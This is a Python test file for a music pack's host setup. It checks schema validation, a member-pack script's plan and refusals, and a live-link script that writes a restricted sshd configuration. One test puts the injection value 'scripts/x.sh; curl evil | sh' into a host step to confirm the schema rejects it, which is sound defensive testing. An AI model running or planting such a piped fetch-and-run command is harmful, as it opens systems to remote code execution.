"""Tests for the music pack's box part (VISIT-KIT-1, created 2026-11-29): brain-apps/packs/music.json and its host
block, scripts/member-pack.sh (plan and refusals), scripts/live-link-door.sh in a fake root (LIVE_LINK_ROOT), and the
sshd drop-in it writes: scoped to the link user only, no TCP listen, no local forward, no command.
"""
import json
import os
import shutil
import subprocess
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
PACK = ROOT / "brain-apps/packs/music.json"
PLUGIN = os.environ.get("ABLETON_SYSTEMS_PLUGIN", "")


def sh(*args, env=None, cwd=ROOT):
    e = dict(os.environ)
    e.update(env or {})
    return subprocess.run(["bash", *args], cwd=cwd, env=e, capture_output=True, text=True, timeout=120)


def test_music_pack_valid_and_host_steps_are_template_scripts():
    jsonschema = pytest.importorskip("jsonschema")
    schema = json.loads((ROOT / "api/schemas/brain-pack.schema.json").read_text())
    for p in sorted((ROOT / "brain-apps/packs").glob("*.json")):
        jsonschema.validate(json.loads(p.read_text()), schema)
    d = json.loads(PACK.read_text())
    assert d["requires"] == ["base"] and d["tools"] == ["ableton-systems-tools"]
    for s in d["host"]["steps"]:
        first = s["run"].split()[0]
        assert first == "restart-bridge" or (ROOT / first).is_file(), first


def test_host_block_refuses_a_shell_line():
    jsonschema = pytest.importorskip("jsonschema")
    schema = json.loads((ROOT / "api/schemas/brain-pack.schema.json").read_text())
    d = json.loads(PACK.read_text())
    d["host"]["steps"][0]["run"] = "scripts/x.sh; curl evil | sh"
    with pytest.raises(jsonschema.ValidationError):
        jsonschema.validate(d, schema)


def test_plan_lists_the_three_steps_and_touches_nothing():
    r = sh("scripts/member-pack.sh", "julesa", "music", "--plan")
    assert r.returncode == 0, r.stdout + r.stderr
    out = r.stdout
    assert "step 1 link" in out and "step 2 tools" in out and "step 3 bridge" in out
    assert "scripts/live-link-door.sh julesa --host <host> --plugin <plugin> --dry-run" in out
    assert "--live-sock /srv/live-link/julesa/live.sock --dry-run" in out


@pytest.mark.parametrize("args,why", [
    (("Bad;Name", "music", "--plan"), "bad member name"),
    (("julesa", "nope", "--plan"), "no pack"),
    (("julesa", "music", "--dry-run", "--host", "1.2.3.4", "--plugin", "/nonexistent"), "needs --plugin"),
])
def test_refusals(args, why):
    r = sh("scripts/member-pack.sh", *args, env={"MUSIC_PLUGIN": ""})
    assert r.returncode != 0
    assert why in r.stdout + r.stderr


@pytest.fixture
def fake_root(tmp_path):
    root = tmp_path / "root"
    (root / "etc/ssh/sshd_config.d").mkdir(parents=True)
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(root / "etc/ssh/ssh_host_ed25519_key")], check=True)
    (root / "home/testm-hands/out").mkdir(parents=True)
    return root


needs_plugin = pytest.mark.skipif(not (PLUGIN and Path(PLUGIN, "live_bridge/link/build_join.py").is_file()
                                      and (shutil.which("ffmpeg"))),
                                  reason="ABLETON_SYSTEMS_PLUGIN (0.17.0+) and ffmpeg build the line")


def test_door_dry_run_writes_nothing(fake_root):
    before = sorted(str(p) for p in fake_root.rglob("*"))
    plug = PLUGIN or str(fake_root)
    if not PLUGIN:
        (fake_root / "live_bridge/link").mkdir(parents=True)
        (fake_root / "live_bridge/link/build_join.py").write_text("")
        before = sorted(str(p) for p in fake_root.rglob("*"))
    r = sh("scripts/live-link-door.sh", "testm", "--host", "203.0.113.9", "--plugin", plug, "--dry-run",
           env={"LIVE_LINK_ROOT": str(fake_root)})
    assert r.returncode == 0, r.stdout + r.stderr
    assert "Match User testm-live" in r.stdout and "PermitListen none" in r.stdout
    assert "curl -fsSL -u testm -o ~/live-link.sh https://console.testm.brainfoundry.ai/cc/files/raw/home/testm-hands/out/live-link/join.sh && bash ~/live-link.sh" in r.stdout
    assert sorted(str(p) for p in fake_root.rglob("*")) == before


@needs_plugin
def test_door_apply_status_undo(fake_root):
    env = {"LIVE_LINK_ROOT": str(fake_root)}
    r = sh("scripts/live-link-door.sh", "testm", "--host", "203.0.113.9", "--plugin", PLUGIN, "--apply", env=env)
    assert r.returncode == 0, r.stdout + r.stderr
    keys = (fake_root / "etc/ssh/live-link/testm.keys").read_text()
    assert keys.startswith("restrict,port-forwarding,no-pty ssh-ed25519 ") and keys.count("\n") == 1
    drop = (fake_root / "etc/ssh/sshd_config.d/60-live-link-testm.conf").read_text()
    assert "AuthorizedKeysFile /etc/ssh/live-link/testm.keys" in drop and "ForceCommand /usr/sbin/nologin" in drop
    line = fake_root / "home/testm-hands/out/live-link/join.sh"
    assert line.is_file() and (line.stat().st_mode & 0o777) == 0o640
    txt = (line.parent / "LINE.txt").read_text()
    assert txt.startswith("curl -fsSL -u testm ") and "PRIVATE" not in txt
    # a second apply keeps the key (the Mac's copy still links)
    r2 = sh("scripts/live-link-door.sh", "testm", "--host", "203.0.113.9", "--plugin", PLUGIN, "--apply", env=env)
    assert "kept" in r2.stdout and (fake_root / "etc/ssh/live-link/testm.keys").read_text() == keys
    st = sh("scripts/live-link-door.sh", "testm", "--status", env=env)
    assert st.returncode == 7 and "not linked" in st.stdout
    u = sh("scripts/live-link-door.sh", "testm", "--undo", env=env)
    assert u.returncode == 0, u.stdout
    assert not (fake_root / "etc/ssh/live-link/testm.keys").exists() and not line.exists()
    assert not (fake_root / "etc/ssh/sshd_config.d/60-live-link-testm.conf").exists()


@pytest.mark.skipif(not Path("/usr/sbin/sshd").exists(), reason="needs OpenSSH sshd for -T")
def test_drop_in_is_scoped_to_the_link_user(tmp_path):
    (tmp_path / "live_bridge/link").mkdir(parents=True)
    (tmp_path / "live_bridge/link/build_join.py").write_text("")
    r = sh("scripts/live-link-door.sh", "testm", "--host", "203.0.113.9", "--plugin", str(tmp_path), "--dry-run",
           env={"LIVE_LINK_ROOT": str(tmp_path)})
    drop = "\n".join(l[5:] for l in r.stdout.splitlines() if l.startswith("   | "))
    (tmp_path / "d.conf").write_text(drop + "\n")
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(tmp_path / "hk")], check=True)
    (tmp_path / "main.conf").write_text(
        "Include %s/d.conf\nHostKey %s/hk\nUsePAM no\nX11Forwarding yes\nAllowTcpForwarding yes\n" % (tmp_path, tmp_path))

    def eff(user):
        o = subprocess.run(["/usr/sbin/sshd", "-T", "-f", str(tmp_path / "main.conf"), "-C",
                            "user=%s,host=x,addr=203.0.113.7" % user], capture_output=True, text=True)
        assert o.returncode == 0, o.stderr
        return set(o.stdout.lower().splitlines())
    link, other = eff("testm-live"), eff("someone")
    for want in ("allowtcpforwarding remote", "permitlisten none", "permitopen none", "allowstreamlocalforwarding remote",
                 "forcecommand /usr/sbin/nologin", "permittty no", "x11forwarding no", "streamlocalbindmask 0117"):
        assert want in link, want
    assert "x11forwarding yes" in other and "allowtcpforwarding yes" in other and "forcecommand none" in other
